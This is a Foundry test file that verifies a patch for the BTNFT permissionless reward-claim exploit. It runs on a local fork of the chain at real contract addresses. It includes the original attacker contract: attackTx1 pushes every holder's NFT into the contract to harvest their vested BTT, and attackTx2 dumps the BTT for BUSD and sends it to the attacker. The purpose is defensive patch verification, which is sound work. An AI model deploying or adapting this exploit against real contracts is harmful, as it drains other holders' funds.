// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// Patch verification for the BTNFT (Apr 2025) permissionless reward claim.
//
// The fix (patch/fix.diff): the `to == address(this)` branch of BTNFT._update() calls
// _checkAuthorized(previousOwner, auth, tokenId) before claimReward(), the OpenZeppelin
// owner/approval check that the override skipped by never calling super._update().
// patch/runtime/<address>.hex is the patched source (patch/src/BTNFT.sol) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-04-BTNFT_exp -vv

interface IBTT {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IBTNFT {
    function totalSupply() external view returns (uint256);
    function ownerOf(uint256) external view returns (address);
    function transferFrom(address, address, uint256) external;
    function approve(address, uint256) external;
    function getClaimReward(uint256 tokenId) external view returns (uint256);
    function vestingSchedules(uint256 tokenId)
        external
        view
        returns (uint256 startAmount, uint256 totalAmount, uint256 startTime, uint256 endTime, uint256 claimedAmount);
}

interface IRouterBTTP {
    function swap(address[2] memory path, bool status_b, uint256 amount_) external;
}

address constant ROUTER_P = 0x82C7c2F46C230aabc806e3A2642F8CFbdD968ED2;
address constant PAIR_P = 0x1e16070a8734B3d686E0CF035c05fBBC1ba21C98;
IBTNFT constant BTNFT_P = IBTNFT(0x0FC91B6Fea2E7A827a8C99C91101ed36c638521B);
IBTT constant BTT_P = IBTT(0xDAd4df3eFdb945358a3eF77B939Ba83DAe401DA8);
IBTT constant BUSD_P = IBTT(0x55d398326f99059fF775485246999027B3197955);

/// AttackerC from test/BTNFT_exp.sol (DeFiHackLabs), unchanged, so it can run against both versions.
contract BTNFTAttacker {
    function attackTx1() external {
        uint256 totalSupply = BTNFT_P.totalSupply();

        for (uint256 i = 1; i < totalSupply; i++) {
            address owner = BTNFT_P.ownerOf(i);
            BTNFT_P.transferFrom(owner, address(BTNFT_P), i);
        }
    }

    function attackTx2() external {
        BTT_P.approve(PAIR_P, type(uint256).max);

        uint256 totalBal = BTT_P.balanceOf(address(this));
        uint256 amountPerLoop = totalBal / 50;

        address[2] memory path;
        path[0] = address(BTT_P);
        path[1] = address(BUSD_P);

        for (uint256 i; i < 50; i++) {
            IRouterBTTP(ROUTER_P).swap(path, false, amountPerLoop);
        }

        BUSD_P.transfer(msg.sender, BUSD_P.balanceOf(address(this)));
    }
}

contract BTNFTPatchTest is Test {
    // ERC721InsufficientApproval(address operator, uint256 tokenId) from OpenZeppelin v5 IERC721Errors
    error ERC721InsufficientApproval(address operator, uint256 tokenId);

    string constant PATCHED_RUNTIME = "patch/runtime/0x0fc91b6fea2e7a827a8c99c91101ed36c638521b.hex";
    bytes32 constant SALT = keccak256("BTNFT_patch");
    address attacker = makeAddr("attacker");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 48472356 - 1);
        vm.label(address(BTNFT_P), "BTNFT");
        vm.label(address(BTT_P), "BTT");
        vm.label(address(BUSD_P), "BUSD");
    }

    function _applyPatch() internal {
        vm.etch(address(BTNFT_P), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attacker harvests every NFT's vested BTT and sells it.
    function test_vulnerable_rewardPotDrained() public {
        uint256 potBefore = BTT_P.balanceOf(address(BTNFT_P));
        vm.startPrank(attacker);
        BTNFTAttacker attC = new BTNFTAttacker{salt: SALT}(); // CREATE2: the fork state already has code at the CREATE address
        attC.attackTx1();
        uint256 harvested = BTT_P.balanceOf(address(attC));
        attC.attackTx2();
        vm.stopPrank();

        emit log_named_decimal_uint("vulnerable: BTNFT BTT before", potBefore, 18);
        emit log_named_decimal_uint("vulnerable: BTT harvested by attacker", harvested, 18);
        emit log_named_decimal_uint("vulnerable: attacker BUSD profit", BUSD_P.balanceOf(attacker), 18);
        assertGt(harvested, 19_000 ether, "attacker harvests other holders' vested BTT");
        assertGt(BUSD_P.balanceOf(attacker), 19_000 ether, "and sells it for BUSD");
        assertEq(BTNFT_P.ownerOf(1) != address(attC), true, "the NFTs never move");
    }

    /// Patched: the same attack reverts on the first tokenId; no BTT leaves BTNFT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 potBefore = BTT_P.balanceOf(address(BTNFT_P));
        (,,,, uint256 claimed1Before) = BTNFT_P.vestingSchedules(1);

        vm.startPrank(attacker);
        BTNFTAttacker attC = new BTNFTAttacker{salt: SALT}(); // CREATE2: the fork state already has code at the CREATE address
        vm.expectRevert(abi.encodeWithSelector(ERC721InsufficientApproval.selector, address(attC), 1));
        attC.attackTx1();
        vm.stopPrank();

        (,,,, uint256 claimed1After) = BTNFT_P.vestingSchedules(1);
        emit log_named_decimal_uint("patched: BTNFT BTT before", potBefore, 18);
        emit log_named_decimal_uint("patched: BTNFT BTT after", BTT_P.balanceOf(address(BTNFT_P)), 18);
        emit log_named_decimal_uint("patched: BTT harvested by attacker", BTT_P.balanceOf(address(attC)), 18);
        assertEq(BTT_P.balanceOf(address(attC)), 0, "attacker harvests nothing");
        assertEq(BTT_P.balanceOf(address(BTNFT_P)), potBefore, "reward pot untouched");
        assertEq(claimed1After, claimed1Before, "holder's entitlement untouched");
        assertEq(BUSD_P.balanceOf(attacker), 0, "no BUSD profit");
    }

    /// Patched: the holder (and an operator the holder approved) can still claim by sending
    /// the NFT to the contract; ordinary transfers keep working.
    function test_patched_ownerCanStillClaim() public {
        _applyPatch();
        uint256 id = 1;
        address holder = BTNFT_P.ownerOf(id);
        uint256 claimable = BTNFT_P.getClaimReward(id);
        assertGt(claimable, 0, "token 1 has vested BTT");
        uint256 holderBefore = BTT_P.balanceOf(holder);

        vm.prank(holder);
        BTNFT_P.transferFrom(holder, address(BTNFT_P), id);
        emit log_named_decimal_uint("patched: holder claimed BTT", BTT_P.balanceOf(holder) - holderBefore, 18);
        assertEq(BTT_P.balanceOf(holder) - holderBefore, claimable, "holder receives the vested amount");
        assertEq(BTNFT_P.ownerOf(id), holder, "claiming does not move the NFT");
        (,,,, uint256 claimed) = BTNFT_P.vestingSchedules(id);
        assertGe(claimed, claimable, "claim recorded");

        // An approved operator may claim token 2 (the holder authorized it).
        uint256 id2 = 2;
        address holder2 = BTNFT_P.ownerOf(id2);
        address operator = makeAddr("operator");
        vm.warp(block.timestamp + 30 days);
        uint256 claimable2 = BTNFT_P.getClaimReward(id2);
        vm.prank(holder2);
        BTNFT_P.approve(operator, id2);
        vm.prank(operator);
        BTNFT_P.transferFrom(holder2, address(BTNFT_P), id2);
        assertEq(BTT_P.balanceOf(operator), claimable2, "approved operator can claim");

        // A stranger still cannot claim token 3.
        address stranger = makeAddr("stranger");
        address holder3 = BTNFT_P.ownerOf(3);
        vm.prank(stranger);
        vm.expectRevert(abi.encodeWithSelector(ERC721InsufficientApproval.selector, stranger, 3));
        BTNFT_P.transferFrom(holder3, address(BTNFT_P), 3);

        // Normal transfers are unchanged.
        address bob = makeAddr("bob");
        vm.prank(holder);
        BTNFT_P.transferFrom(holder, bob, id);
        assertEq(BTNFT_P.ownerOf(id), bob, "ordinary transfer works");
    }
}
